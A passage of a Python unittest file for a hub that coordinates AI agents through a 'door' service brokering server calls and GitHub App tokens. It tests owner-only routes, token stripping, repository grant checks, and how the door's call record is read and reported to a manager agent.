        sent = [(path, auth, body) for _, path, auth, body in StubDoor.calls if path == "/github/app-code"]
        self.assertEqual(sent, [("/github/app-code", "Bearer token-secret", {"code": code, "repo": "acme/source"})])
        stored = [r["body"] for r in hub.q("SELECT body FROM ui_controls WHERE route='door/repo-app'")]
        self.assertTrue(stored and all(code not in b for b in stored))
        self.assertEqual(hub.REPO_APP_PENDING, {})
        self.assertEqual(hub.repo_apps_kept(), {"acme/source"})    # the hub's own record keeps it the owner's
        # a refusal of the door's is the command's, with its words; a code of another form never leaves the hub
        StubDoor.answers["/github/app-code"] = (400, {"error": "the App is not of acme, the repository's owner"})
        status, answer = self.owner("/ui/door/repo-app", code="b2", repo="acme/source")
        self.assertEqual(status, 409, answer)
        self.assertIn("not of acme", answer["error"])
        StubDoor.calls = []
        self.assertEqual(self.owner("/ui/door/repo-app", code="a b", repo="acme/source")[0], 400)
        self.assertEqual(StubDoor.calls, [])

    def test_owner_repo_reach_asks_door_strips_extra_fields_and_refuses_non_owner(self):
        """M5: POST /ui/door/repo-reach is owner-only (never an agent route), forwards {repo_id, known} to the door's
        POST /github/repo-reach, returns only ids/counts/fixed words, and refuses non-owner callers and bad bodies
        without contacting the door."""
        self.assertIn("/ui/door/repo-reach", hub.MANAGER_OPS["owner"])
        StubDoor.calls = []
        StubDoor.answers["/github/repo-reach"] = (200, {
            "repo_id": 42, "in": "no", "apps": ["12345", "99001"], "known": {"12345": [1], "99001": [2]},
            "token": "ghs_must_not_leak", "full_name": "acme/source",
            "installations": [{"app_id": "12345", "installation": 77, "selection": "selected", "total_count": 2,
                               "read": 2, "direct": "no", "in": "no", "known": [1], "token": "ghs_row_secret"}]})
        status, answer = self.owner("/ui/door/repo-reach", repo_id=42, known={"12345": [1], "99001": [2]})
        self.assertEqual(status, 200, answer)
        self.assertEqual(answer["in"], "no")
        self.assertNotIn("ghs_", json.dumps(answer))
        self.assertNotIn("acme/source", json.dumps(answer))
        sent = [(path, auth, body) for _, path, auth, body in StubDoor.calls if path == "/github/repo-reach"]
        self.assertEqual(sent, [("/github/repo-reach", "Bearer token-secret",
                                 {"repo_id": 42, "known": {"12345": [1], "99001": [2]}})])
        # door 503 (busy), 400 -> 409, 502 -> 502
        for door_code, want_code in ((503, 503), (400, 409), (502, 502)):
            StubDoor.answers["/github/repo-reach"] = (door_code, {"error": f"door-{door_code}"})
            status, answer = self.owner("/ui/door/repo-reach", repo_id=42, known={"12345": [1]})
            self.assertEqual(status, want_code, (door_code, answer))
        # invalid body and non-owner caller never reach the door
        StubDoor.calls = []
        for bad in ({"repo_id": "42", "known": {"12345": [1]}}, {"repo_id": 42, "known": {"12345": [42]}},
                    {"repo_id": 42, "known": {"12345": [1]}, "extra": 1}):
            self.assertEqual(self.owner("/ui/door/repo-reach", **bad)[0], 400, bad)
        status, _ = self.request("/ui/door/repo-reach",
                                 self.command(repo_id=42, known={"12345": [1]}), source="127.0.0.9")
        self.assertEqual(status, 403)
        self.assertEqual(StubDoor.calls, [])

    def test_a_github_app_item_and_the_id_of_the_app_that_the_app_made(self):
        options = ["Make the App on GitHub", "Not now"]
        with self.assertRaisesRegex(hub.ToolError, "needs options"):
            hub.t_raise_needs_you("manager", {"title": "A GitHub App for Acme", "why": "Agents get no token there.",
                                              "what_to_do": "Make it on GitHub.", "github_app": "Acme"})
        with self.assertRaisesRegex(hub.ToolError, "its login"):
            hub.t_raise_needs_you("manager", {"title": "A GitHub App for Acme", "why": "Agents get no token there.",
                                              "what_to_do": "Make it on GitHub.", "github_app": "a b",
                                              "options": options})
        said = hub.t_raise_needs_you("manager", {"title": "A GitHub App for Acme", "why": "Agents get no token there.",
                                                 "what_to_do": "Make it on GitHub.", "github_app": "Acme",
                                                 "options": options})
        self.assertIn("GitHub's own page that makes a private App in Acme", said.replace("\n", " "))
        need = hub.q1("SELECT * FROM needs ORDER BY id DESC LIMIT 1")
        self.assertEqual(hub.need_view(need)["github_app"], "Acme")
        status, answer = self.owner("/ui/door/github-app", owner="Acme", app_id="777")
        self.assertEqual(status, 200, answer)
        self.assertEqual(self.origin_team()["door"]["github_apps"], {"acme": "777"})
        view = self.request("/ui/door?db=test-generation", source=OWNER)[1]
        self.assertEqual(view["github_apps"], {"acme": "777"})
        with patch.object(hub, "github_app", lambda: None):
            github = self.request("/ui/team?db=test-generation", source=OWNER)[1]["github"]
        self.assertEqual((github["app"], github["app_id"]), (True, "777"))
        self.assertEqual(self.owner("/ui/door/github-app", owner="Acme", app_id="x")[0], 400)
        # H2 (windows-app-plan-v2.md 5.3): an owner whose PC cannot keep the door gets no card of it, door or not
        with patch.object(hub, "owner_computer", lambda: {"kind": "windows", "label": "PC", "can": ["agents"]}), \
                self.assertRaisesRegex(hub.ToolError, "The owner's computer is a PC, and its app cannot set up the "
                                                      "door to the servers and approve its calls yet, so the hub "
                                                      "offers no door"):
            hub.t_raise_needs_you("manager", {"title": "A GitHub App for Acme", "why": "Agents get no token there.",
                                              "what_to_do": "Make it on GitHub.", "github_app": "Acme",
                                              "options": options})
        team = self.origin_team()
        del team["door"]
        self.write_team(team)
        with self.assertRaisesRegex(hub.ToolError, "no door"):
            hub.t_raise_needs_you("manager", {"title": "A GitHub App for Acme", "why": "Agents get no token there.",
                                              "what_to_do": "Make it on GitHub.", "github_app": "Acme",
                                              "options": options})

    def test_a_door_that_refuses_gives_no_token_and_the_hub_uses_no_key_of_its_own(self):
        StubDoor.answers["/github/token"] = (403, {"error": "vps is not in the door's access file"})
        with patch.object(hub, "github_app", lambda: self.fail("a hub with a door reads no App key")):
            with self.assertRaisesRegex(hub.GitHubError, "not in the door's access file"):
                hub.github_tokens({"acme/web": "read"}, "vps")

    def test_a_hub_with_no_door_keeps_its_own_key(self):
        team = self.origin_team()
        del team["door"]
        self.write_team(team)
        with patch.object(hub, "github_app", lambda: None):
            with self.assertRaisesRegex(hub.GitHubError, "the hub has no GitHub App yet"):
                hub.github_tokens({"acme/web": "read"}, "vps")
        self.assertEqual(StubDoor.calls, [])

    def test_the_record_each_minute_and_a_door_that_stops_is_said_until_somebody_acts(self):
        """The door's record each minute, and a door that does not answer. Its tell was a mark in memory, said once:
        a dropped line left the fleet with no token and no door call, and nobody acting on it, while a restart of the
        hub told it again as news. The believable bugs: a restart makes a new first tell, or loses the count; the line
        never comes again, comes after the Mac's 12 readings (12 minutes of reads), or wakes the manager; a card made
        from it is refused, does not hold it, or a card of the hub's own door kinds that names it holds it; a task does
        not hold it in the sweep; the count that a closed card or an ended task starts again, or the gap's ceiling,
        is the Mac's; "the door answers again" comes at each read; the record stays after the door answers, or after
        the door left team.json, so that a new door that does not answer is never told."""
        StubDoor.answers["/record"] = (200, {"entries": [
            {"n": 1, "ts": 1.0, "caller": "vps", "target": "web-1", "action": "restart", "kind": "rule",
             "outcome": "done", "why": "a rule call", "task": "T-41"},
            {"n": 2, "ts": 2.0, "caller": "vps", "target": "web-1", "action": "install", "kind": "own",
             "outcome": "done", "why": "vps's own call, which it answers for: the host form install",
             "task": "T-41; and words that are no task's code"}], "last": 2})
        hub.DOOR.update(read_at=0.0, error=None, misses=0)
        self.assertEqual(hub.door_sweep(t0=100.0), 2)
        self.assertEqual(StubDoor.calls[-1][1:3], ("/record?after=0", "Bearer record-secret"))
        self.assertEqual(hub.q1("SELECT COUNT(*) n FROM door_record")["n"], 2)
        # the task that the caller named with its call, as the door wrote it: only a task's code is kept
        self.assertEqual([r["task"] for r in hub.q("SELECT task FROM door_record ORDER BY n")], ["T-41", None])
        self.assertIsNone(hub.door_sweep(t0=120.0))         # once a minute
        StubDoor.answers["/record"] = (503, {})

        def said():
            return [(r["text"], json.loads(r["extra"] or "{}")) for r in hub.q(
                "SELECT text, extra FROM events WHERE agent='manager' AND text LIKE '%door%' ORDER BY id")]

        def again():
            return [x for x in said() if x[0].startswith("[hub] Again, as first told")]

        def told():
            return [x for x in said() if x[0].startswith("[hub] The door does not answer")]

        def reads(count, every=100.0):
            for _ in range(count):
                hub.door_sweep(t0=hub.DOOR["read_at"] + every)
        # a single failed read (a release restart of fleet-door.service) says nothing and sends no "answers again"
        hub.door_sweep(t0=200.0)
        self.assertEqual((told(), hub.kv_get(hub.DOOR_DOWN_KEY)), ([], None))
        StubDoor.answers["/record"] = (200, {"entries": [], "last": 2})
        hub.door_sweep(t0=300.0)
        self.assertEqual((said(), hub.DOOR["error"]), ([], None))
        # two failed reads in a row tell the manager once, loud, and name the Linux server (not a Mac)
        StubDoor.answers["/record"] = (503, {})
        hub.door_sweep(t0=400.0)
        self.assertEqual((told(), hub.kv_get(hub.DOOR_DOWN_KEY)), ([], None))
        hub.door_sweep(t0=500.0)
        hub.door_sweep(t0=600.0)
        self.assertEqual(told(), [(hub.DOOR_DOWN_LINE, {})])                # once, loud
        self.assertIn('name "the door does not answer" in it', hub.DOOR_DOWN_LINE)
        self.assertIn("Linux service on its server (not on a Mac", hub.DOOR_DOWN_LINE)
        hub.DOOR.update(read_at=0.0, error=None, misses=0)                  # a restart of the hub
        hub.door_sweep(t0=700.0)
        self.assertEqual(len(told()), 1)                                    # no new first tell
        record = json.loads(hub.kv_get(hub.DOOR_DOWN_KEY))
        self.assertEqual((record["fault"], record["first"], record["seen"]), ("down", 500.0, 2))
        reads(hub.DOOR_TOLD_START - 3)
        self.assertEqual(again(), [])                                       # not after 12 reads of a Mac's pace
        reads(1)                                                            # 60 reads: about an hour
        (line, extra), = again()
        self.assertIn("still so now: The door does not answer: no host read", line)
        self.assertTrue(line.endswith("If an open card or task of yours asks for this in other words, raise no "
                                      "second card or task; when you raise that card again with replaces, name "
                                      "\"the door does not answer\" in it. If the owner's own words keep it as it "
                                      "is, raise nothing."), line)
        self.assertEqual(extra, hub.LATER_SAY)                              # quiet: with the manager's next read
        self.assertFalse(hub.card_route("The door does not answer", line, "", "", []) or hub.card_sign_in([line]))
        # a door card of the hub's own kinds that names it holds nothing, here and through the sweep below
        hub.ins("INSERT INTO needs(title, why, todo, raised, by, door_call) VALUES(?, ?, ?, ?, 'manager', ?)",
                ("Run one root script: the door does not answer", "w", "d", hub.now(), "ab" * 32))
        self.assertIsNone(hub.told_acted(hub.DOOR_DOWN_NAMES, 0, tasks=True))

        def record():
            return json.loads(hub.kv_get(hub.DOOR_DOWN_KEY))

        def crossing():             # the next read is the crossing of the count
            hub.kv_set(hub.DOOR_DOWN_KEY, json.dumps(dict(record(), seen=record()["next"] - 1)))
        # a task of the manager's that names it holds the count, through the sweep; its end starts the count again
        task = hub.ins("INSERT INTO tasks(title, owner, requester, state, created) VALUES(?, 'vps', 'manager', "
                       "'working', ?)", ("Find out why the door does not answer", hub.now()))
        crossing()
        reads(2)
        self.assertEqual((len(again()), record()["held"]), (1, ["task", task]))
        hub.q("UPDATE tasks SET state='completed', delivered=? WHERE id=?", (hub.now(), task))
        reads(1)
        self.assertEqual((record()["held"], record()["seen"], record()["next"]), (None, 0, hub.DOOR_TOLD_START))
        # the card made from the line passes the hub's own checks, and holds the count
        raised = hub.t_raise_needs_you("manager", {
            "title": "The door does not answer", "why": "No server call runs and no GitHub token is made.",
            "what_to_do": "Switch on the door's server.", "options": ["It is on", "Not now"], "reason": "person",
            "details": line})
        card = int(raised.split("N-")[1].split(".")[0])
        crossing()
        reads(5)
        self.assertEqual((len(again()), record()["held"]), (1, ["need", card]))
        # the owner answers it while the door stays down: the count starts again at the door's own pace, not 12
        hub.q("UPDATE needs SET answer='I switched it on.', answered=?, answered_by=NULL WHERE id=?", (hub.now(), card))
        reads(hub.DOOR_TOLD_START)                  # the first of these starts the count again
        self.assertEqual(len(again()), 1)
        reads(1)
        self.assertEqual(len(again()), 2)
        self.assertIn("with the owner's answer \"I switched it on.\"", again()[-1][0])
        # the gap stops growing at about 7 days of the door's reads, not of a Mac's
        hub.kv_set(hub.DOOR_DOWN_KEY, json.dumps(dict(record(), gap=8000, next=record()["seen"] + 1)))
        reads(1)
        self.assertEqual((len(again()), record()["gap"]), (3, hub.DOOR_TOLD_MOST))
        StubDoor.answers["/record"] = (200, {"entries": [], "last": 2})
        reads(1)
        self.assertEqual(StubDoor.calls[-1][1], "/record?after=1")      # its own last line again: the same record
        reads(2)
        back = ("[hub] The door answers again.", {})
        self.assertEqual([x for x in said() if x == back], [back])          # once, not at each read
        self.assertIsNone(hub.kv_get(hub.DOOR_DOWN_KEY))                    # the next stop is news again
        StubDoor.answers["/record"] = (503, {})
        reads(1)
        self.assertEqual(len(told()), 1)                                    # one failed read after recovery stays quiet
        reads(1)
        self.assertEqual(len(told()), 2)
        # a door that left team.json takes its record along: a new door that does not answer is news, loud
        team = self.origin_team()
        door = team.pop("door")
        self.write_team(team)
        reads(1)
        self.assertIsNone(hub.kv_get(hub.DOOR_DOWN_KEY))
        team["door"] = door
        self.write_team(team)
        reads(1)
        self.assertEqual(len(told()), 2)
        reads(1)
        self.assertEqual((len(told()), told()[-1]), (3, (hub.DOOR_DOWN_LINE, {})))

    def test_the_record_of_a_door_that_was_built_again_is_read_from_its_first_line(self):
        """A door built again (a new server, or its state folder lost) numbers its record from 1. Asked after the
        hub's own newest line, it gave nothing until it passed that number, and then its first lines were never read:
        a repository that it made was not the door's for grant_check. The hub asks again for its own last line: a
        door whose newest line is below it, or whose line of that number is another call, has a new record, whose
        lines come after the hub's own (the kv key door_record_base, so a restart of the hub keeps it)."""
        def line(n, ts, **more):
            return dict({"n": n, "ts": ts, "caller": "vps", "target": "web-1", "action": "restart", "kind": "rule",
                         "outcome": "done", "why": "a rule call"}, **more)
        def last_record():     # a made line starts the github-reach thread, whose call can come last
            return [c for c in StubDoor.calls if c[1].startswith("/record")][-1][1]
        made = {"target": "github:acme", "action": "repo-new", "why": "a new private repository"}
        StubDoor.answers["/record"] = (200, {"entries": [line(1, 1.0), line(2, 2.0)], "last": 2})
        hub.DOOR.update(read_at=0.0, error=None, misses=0)
        self.assertEqual(hub.door_sweep(t0=100.0), 2)
        StubDoor.answers["/record"] = (200, {"entries": [], "last": 1})        # built again, after its first call
        self.assertEqual(hub.door_sweep(t0=200.0), 0)
        self.assertEqual((last_record(), hub.kv_get("door_record_base")), ("/record?after=1", "2"))
        StubDoor.answers["/record"] = (200, {"entries": [line(1, 300.0, made="acme/newapp", **made)], "last": 1})
        self.assertEqual(hub.door_sweep(t0=300.0), 1)
        self.assertEqual(last_record(), "/record?after=0")
        self.assertTrue(hub.door_made("acme/newapp"))
        # Built again once more, and its count passed the hub's before the hub could read it: its line 1 is another.
        StubDoor.answers["/record"] = (200, {"entries": [line(1, 350.0), line(2, 351.0)], "last": 3})
        self.assertEqual(hub.door_sweep(t0=400.0), 0)
        self.assertEqual((last_record(), hub.kv_get("door_record_base")), ("/record?after=0", "3"))
        StubDoor.answers["/record"] = (200, {"entries": [line(1, 350.0), line(2, 351.0),
                                                         line(3, 352.0, made="acme/second", **made)], "last": 3})
        self.assertEqual(hub.door_sweep(t0=500.0), 3)
        self.assertEqual([(r["n"], r["made"]) for r in hub.q("SELECT n, made FROM door_record ORDER BY n")],
                         [(1, None), (2, None), (3, "acme/newapp"), (4, None), (5, None), (6, "acme/second")])
        self.assertTrue(hub.door_made("acme/second"))
        StubDoor.answers["/record"] = (200, {"entries": [line(3, 352.0, made="acme/second", **made)], "last": 3})
        self.assertEqual(hub.door_sweep(t0=600.0), 1)                       # the same record: nothing new
        self.assertEqual((last_record(), hub.kv_get("door_record_base")), ("/record?after=2", "3"))
        self.assertEqual(hub.q1("SELECT COUNT(*) n FROM door_record")["n"], 6)

    def test_the_manager_hears_what_the_door_says_of_a_server_that_it_turned_off(self):
        """The door goes on alone with a power-off-on that broke off (door.py, end_off_on): its words have no caller,
        so the hub tells the manager each of them once. The words of a call go to its caller, and tell nobody."""
        t0 = hub.now()

        def line(n, **more):
            return dict({"n": n, "ts": t0 - 5, "caller": "vps", "target": "hetzner:main", "action": "power-off-on",
                         "kind": "rule", "outcome": "failed", "why": f"cp-{n} IS OFF", "via": "door"}, **more)
        lines = [line(1), line(2, via="agent"), line(3, action="restart"), line(4, ts=t0 - 90000),
                 line(5, outcome="done", why="cp-1 is on again")]
        StubDoor.answers["/record"] = (200, {"entries": lines, "last": 5})
        hub.DOOR.update(read_at=0.0, error=None, misses=0)
        for later in (0, 100):                              # the hub reads its last line again
            hub.door_sweep(t0=t0 + later)
        said = [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND kind='say' AND "
                                         "text LIKE '%power-off-on%' ORDER BY id")]
        self.assertEqual(said, ["[hub] The door on a power-off-on of vps, hetzner:main: cp-1 IS OFF",
                                "[hub] The door on a power-off-on of vps, hetzner:main: cp-1 is on again"])
        StubDoor.answers["/record"] = (200, {"entries": [
            line(n, action="uncordon", target="gitops:acme/cluster", via="agent") for n in range(6, 40)], "last": 39})
        hub.door_sweep(t0=t0 + 200)
        self.assertEqual(hub.q1("SELECT COUNT(*) c FROM door_record WHERE action='uncordon'")["c"], 34)
        self.assertIn("vps's power-off-on that failed: hetzner:main (cp-1 IS OFF)",     # they do not push it out
                      hub.t_see_history("manager", {"what": "door", "window": 7}))

    def test_a_hub_that_was_away_for_days_still_hears_of_a_server_that_is_off(self):
        """Of the lines that it reads that late, the last one of each target: an earlier one says what is over."""
        t0 = hub.now()

        def line(n, target, outcome, why, hours):
            return {"n": n, "ts": t0 - hours * 3600, "caller": "vps", "target": target, "action": "power-off-on",
                    "kind": "rule", "outcome": outcome, "why": why, "via": "door"}
        StubDoor.answers["/record"] = (200, {"entries": [
            line(1, "hetzner:main", "failed", "cp-1 IS OFF", 80), line(2, "hetzner:two", "failed", "cp-9 IS OFF", 79),
            line(3, "hetzner:two", "done", "cp-9 is on again", 78),
            line(4, "hetzner:main", "failed", "the door stops after a day: cp-1 was off", 56)], "last": 4})
        hub.DOOR.update(read_at=0.0, error=None, misses=0)
        for later in (0, 100):
            hub.door_sweep(t0=t0 + later)
        said = [r["text"] for r in hub.q("SELECT text FROM events WHERE agent='manager' AND kind='say' AND "
                                         "text LIKE '%power-off-on%' ORDER BY id")]
        self.assertEqual(said, ["[hub] The door on a power-off-on of vps, hetzner:two, 3 days ago: cp-9 is on again",
                                "[hub] The door on a power-off-on of vps, hetzner:main, 2 days ago: the door stops "
                                "after a day: cp-1 was off"])

    def test_a_refusal_in_the_read_that_brings_full_access_is_told(self):
        """The door's record and its word of the modes come in one read. The hub keeps the read's lines before it takes
        the word, so a root script that the door refused just before it took the owner's Full access is in the record
        that the news reads (door_full_waiting; a review of 20 November 2026: on 13 November the door refused three
        times in the minute before it took his Full access)."""
        self.grant(agent="vps", server="web-1", level="fix")
        mine = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Read the checkout logs','vps','working')")
        waits = hub.ins("INSERT INTO tasks(title,owner,state) VALUES('Ship the waiting fixes','vps','working')")
        t = time.time()
        card = run_card(script="journalctl -u app\n")
        hub.q("UPDATE door_record SET task=? WHERE call=?", (f"T-{mine}", card["door_call"]))
        nid = int(hub.t_raise_needs_you("manager", card).split("N-")[1].split(".")[0])
        full = {"v": 1, "kind": "door-mode", "fleet": hub.fleet_id(), "host": "web-1", "mode": "full",
                "at": int(t) - 100}
        hub.q("UPDATE needs SET approval=?, answer='answered', chosen=1, answered=? WHERE id=?",
              (json.dumps({"statement": json.dumps(full, sort_keys=True, separators=(",", ":")), "signature": "c2ln"}),
               t - 90, nid))
        top = hub.q1("SELECT MAX(n) n FROM door_record")["n"]
        hub.DOOR.update(read_at=0.0, error=None)
        StubDoor.answers["/record"] = (200, {"entries": [], "last": top, "modes": {"web-1": {"mode": "auto"}}})
        self.assertEqual(hub.door_sweep(t0=t + 10), 0)

        def told():
            return [r["task"] for r in hub.q("SELECT task FROM events WHERE agent='vps' AND kind='say' AND "
                                             "text LIKE '%Full access on web-1 now%' ORDER BY id")]
        # a full page: the door has more lines after it, so its word waits for the read that brings them
        page = [{"n": top + i, "ts": t + 20, "caller": "lead", "target": "db-1", "action": "uptime", "kind": "rule",
                 "outcome": "done", "why": "a rule call"} for i in range(1, hub.DOOR_PAGE + 1)]
        full_word = {"web-1": {"mode": "full", "at": full["at"]}}
        StubDoor.answers["/record"] = (200, {"entries": page, "last": top + hub.DOOR_PAGE + 1, "modes": full_word})
        self.assertEqual(hub.door_sweep(t0=t + 80), hub.DOOR_PAGE)
        self.assertEqual(told(), [])
        script = b"apt-get install --only-upgrade openssl\n"
        StubDoor.answers["/record"] = (200, {"entries": [page[-1], {
            "n": top + hub.DOOR_PAGE + 1, "ts": t + 50, "caller": "vps", "target": "web-1", "action": "run",
            "kind": "refused", "outcome": "refused",
            "why": f"run {door_targets.NO_BOX}, which no grant on web-1 covers.",
            "sha256": hub.door_call_hash("web-1", "run", [], script), "task": f"T-{waits}"}],
            "last": top + hub.DOOR_PAGE + 1, "modes": full_word})
        self.assertEqual(hub.door_sweep(t0=t + 140), 2)
        self.assertEqual(told(), [mine, waits])

    def test_a_repository_that_the_door_made_reaches_the_hub_and_the_manager_gives_it_up_to_write(self):
        """New-projects plan N3: the door's record line names what a repo-new made, the hub keeps it in its copy, and
        grant_check lets the manager give that repository, at write at most, to an agent that holds no server through
        the door."""
        StubDoor.answers["/record"] = (200, {"entries": [
            {"n": 1, "ts": 1.0, "caller": "vps", "target": "github:acme", "action": "repo-new", "kind": "rule",
             "outcome": "done", "why": "a new private repository", "made": "acme/newapp"},
            {"n": 2, "ts": 2.0, "caller": "vps", "target": "github:acme", "action": "repo-new", "kind": "rule",
             "outcome": "done", "why": "x", "made": "not a name"}], "last": 2})
        hub.DOOR.update(read_at=0.0, error=None, misses=0)
        self.assertEqual(hub.door_sweep(t0=100.0), 2)
        self.assertEqual([r["made"] for r in hub.q("SELECT made FROM door_record ORDER BY n")], ["acme/newapp", None])
        team = self.origin_team()
        team["agents"]["studio"]["role"] = "worker"
        team["agents"]["vps"]["servers"] = {"web-1": "fix"}
        self.write_team(team)
        self.assertIsNone(hub.grant_check("studio", "repo:acme/NewApp", "write"))
        self.assertIn("at write at most", hub.grant_check("studio", "repo:acme/newapp", "deploy"))
        self.assertIn("holds a server through the door", hub.grant_check("vps", "repo:acme/newapp", "read"))
        self.assertIn("not in the grantable pool", hub.grant_check("studio", "repo:acme/other", "read"))
        # A repository that the fleet holds goes by the default at read, but the door commits for an Operator to each
        # repository that it holds, at any level (DoorAccess.operatorGitHub): only the owner's own level of write
        # opens it (the Door area's read of 26 November 2026). Bug: a default read to an Operator becomes the door's
        # commits, whose push the repository's jobs run beside their secrets.
        team["agents"]["studio"]["repos"] = {"acme/site": "read"}
        self.write_team(team)
        # what the App reaches, read here to its end: the hub reads it in a thread of its own, which can still run at a
        # card's check below ("the hub cannot tell yet whether acme/site exists"), as a fast disk showed (Release, 27
        # November 2026). A reading in flight ends first, on the hub's own signal, and no new one starts while fresh
        self.addCleanup(hub.GITHUB_REACH.update, at=None, reach=None, reading=False, error=None)
        StubDoor.answers["/github/reach"] = (200, {"pages": {}, "all": [], "repos": ["acme/site"], "many": [],
                                                   "install": None})
        with hub.GITHUB_REACH_DONE:
            self.assertTrue(hub.GITHUB_REACH_DONE.wait_for(lambda: not hub.GITHUB_REACH["reading"], 30))
        hub.github_reach_refresh()
        self.assertEqual(hub.github_repo_known("acme/site"), ("reached", None))
        self.assertIsNone(hub.grant_check("studio", "repo:acme/site", "read"))
        said = hub.grant_check("vps", "repo:acme/site", "read")
        self.assertIn("only the owner's own level of write", said)
        # and it names the one route that settles it, so the manager does not loop between grant_access and a card:
        # the agent that holds it at that level does that part (card_access refuses the owner's card then), else the
        # owner's card for this agent (the coordinator's validator of 26 November 2026)
        self.assertIn("studio holds it at that level: give that part of the work to studio with create_task", said)
        self.assertNotIn("raise_needs_you", said)
        self.assertIsNotNone(hub.card_access("repo:acme/site", "read", agent="vps"))
        said = hub.grant_check("vps", "repo:acme/site", "write")
        self.assertIn('raise_needs_you(needs_access="repo:acme/site", needs_level="write", needs_agent="vps")', said)
        self.assertIsNone(hub.card_access("repo:acme/site", "write", agent="vps"))
        # the agent that asks holds it at that level itself: nothing to give, and no route to a card that card_access
        # refuses (the repo-reach validator's D2). Bug: the words send the manager to the owner's card, which is refused
        repos = team["agents"]["vps"].get("repos")
        team["agents"]["vps"]["repos"] = dict(repos or {}, **{"acme/site": "read"})
        self.write_team(team)
        said = hub.grant_check("vps", "repo:acme/site", "read")
        self.assertIn("vps holds it at read already: nothing to give.", said)
        self.assertNotIn("raise_needs_you", said)
        self.assertIsNotNone(hub.card_access("repo:acme/site", "read", agent="vps"))
        if repos is None:
            team["agents"]["vps"].pop("repos")
        else:
            team["agents"]["vps"]["repos"] = repos
        # and above the default, the refusal names no lower give then
        team["agents"]["studio"]["repos"] = {"acme/site": "write"}
        self.write_team(team)
        said = hub.grant_check("studio", "repo:acme/site", "write")
        self.assertIn("studio holds it at write already: nothing to give.", said)
        self.assertNotIn("Give read only if", said)
        team["agents"]["studio"]["repos"] = {"acme/site": "read"}
        team["resources"] = {"repo:acme/site": {"max": "read"}}
        self.write_team(team)
        self.assertIn("only the owner's own level of write", hub.grant_check("vps", "repo:acme/site", "read"))
        # the pool that see_capacity shows names no agent that grant_check refuses
        def eligible():
            return {p["resource"]: p["eligible"] for p in hub.grant_pool(["studio", "vps"])}["repo:acme/site"]
        self.assertEqual(eligible(), ["studio"])
        team["resources"] = {"repo:acme/site": {"max": "write"}}
        self.write_team(team)
        self.assertIsNone(hub.grant_check("vps", "repo:acme/site", "read"))
        self.assertEqual(eligible(), ["studio", "vps"])

    def test_the_manager_reads_the_record(self):
        """Since 11 November 2026 the door calls no model: a call outside the rules is the agent's own call, and the
        manager's weekly read names whose it was."""
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why) VALUES(1,?,?,?,?,?,?,?)",
              (hub.now(), "vps", "web-1", "install", "own", "done",
               "vps's own call, which it answers for: the host form install"))
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why) VALUES(2,?,?,?,?,?,?,?)",
              (hub.now(), "vps", "web-1", "exec", "refused", "refused", "bash is a shell"))
        # the door's own form of a node call that failed (door.py, call): the call, then its run, cut at 300
        run = ". door-cordon-node.yml of acme/cluster: run 12345678901 ended cancelled, in Cordon one browser node / " \
              "Check the cluster and cordon the node (https://github.com/acme/cluster/actions/runs/12345678901)"
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why) VALUES(3,?,?,?,?,?,?,?)",
              (hub.now(), "operator-of-the-shop", "gitops:acme/cluster", "cordon", "own", "failed",
               ("operator-of-the-shop's own call, which it answers for: a cordon of the node "
                "shop-cluster-browser-hel1-long-node-name through door-cordon-node.yml" + run)[:300]))
        hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why) VALUES(4,?,?,?,?,?,?,?)",
              (hub.now(), "vps", "gitops:acme/cluster", "uncordon", "rule", "failed",
               ("an uncordon of the node app-node-2 through uncordon-node.yml" + run)[:300]))
        for n in range(5, 24):         # 20 own calls that failed in all: they push out no own call that ran
            hub.q("INSERT INTO door_record(n,ts,caller,target,action,kind,outcome,why) VALUES(?,?,?,?,?,?,?,?)",
                  (n, hub.now(), "vps", "gitops:acme/cluster", "cordon", "own", "failed", "a cordon of the node x"))
        text = hub.t_see_history("manager", {"what": "door", "window": 7})
        self.assertIn("1 own done, 20 own failed, 1 refused refused, 1 rule failed", text)
        self.assertIn("vps's own call: web-1 install (the host form install)", text)
        # a node call that failed can leave a node closed: the manager reads which node, and no count alone says so
        self.assertIn("operator-of-the-shop's own call that failed: gitops:acme/cluster cordon (a cordon of the node "
                      "shop-cluster-browser-hel1-long-node-name through door-cordon-node.yml. ", text)
        self.assertIn("vps's uncordon that failed: gitops:acme/cluster (an uncordon of the node app-node-2 ", text)
        self.assertNotIn("judge", text)
        self.assertIn("refused: vps web-1 exec: bash is a shell", text)


class DoorCalls(Access):
    """The door as one more holder: the owner grants it a secret, the copy waits, and only the door's address gets it."""

    def setUp(self):
        super().setUp()
        team = self.origin_team()
        team["logins"] = {"bws://00000001-0000-4000-8000-000000000000": {
            "kind": "api_key", "env": "CLOUDFLARE_API_TOKEN", "title": "Cloudflare token"}}
        team["door"] = {"address": DOOR, "port": 8766}
        self.write_team(team)
        self.ref = "bws://00000001-0000-4000-8000-000000000000"

    @staticmethod
    def no_door_round(*started):
        """In this block no door round of the owner's Mac gives the door a change, until the test sets the Mac's word
        (DOOR_HELD); started: when the Mac's last rounds started (door_round_seen). The three are the hub's own lists,
        which other tests' reads of GET /ui/door fill."""
        stack = contextlib.ExitStack()
        stack.enter_context(patch.object(hub, "DOOR_ROUNDS", list(started)))
        stack.enter_context(patch.dict(hub.DOOR_HELD, {"at": None}))
        stack.enter_context(patch.object(hub, "DOOR_OLD_READS", []))
        return stack

    def test_the_owner_gives_the_door_a_secret_and_takes_it_back(self):
        status, receipt = self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        self.assertEqual((status, receipt.get("changed")), (200, True), receipt)
        self.assertEqual(self.origin_team()["door"]["secrets"], [self.ref])
        status, receipt = self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="read")
        self.assertEqual(status, 400)
        status, receipt = self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant=None)
        self.assertEqual((status, receipt.get("changed")), (200, True), receipt)
        self.assertNotIn("secrets", self.origin_team()["door"])

    def test_the_app_writes_the_door_s_entry_and_reads_what_keeps_the_door(self):
        """DevOps plan 13, item 1: the app writes the door's address when it finds the door by its tag, with no step of
        the owner's; GET /ui/door gives it back with the credentials and each agent's machine address."""
        self.owner("/ui/secrets/grant", login=self.ref, agent="door", grant="use")
        status, receipt = self.owner("/ui/door", address="127.0.0.21", port=8766)
        self.assertEqual((status, receipt.get("changed")), (200, True), receipt)
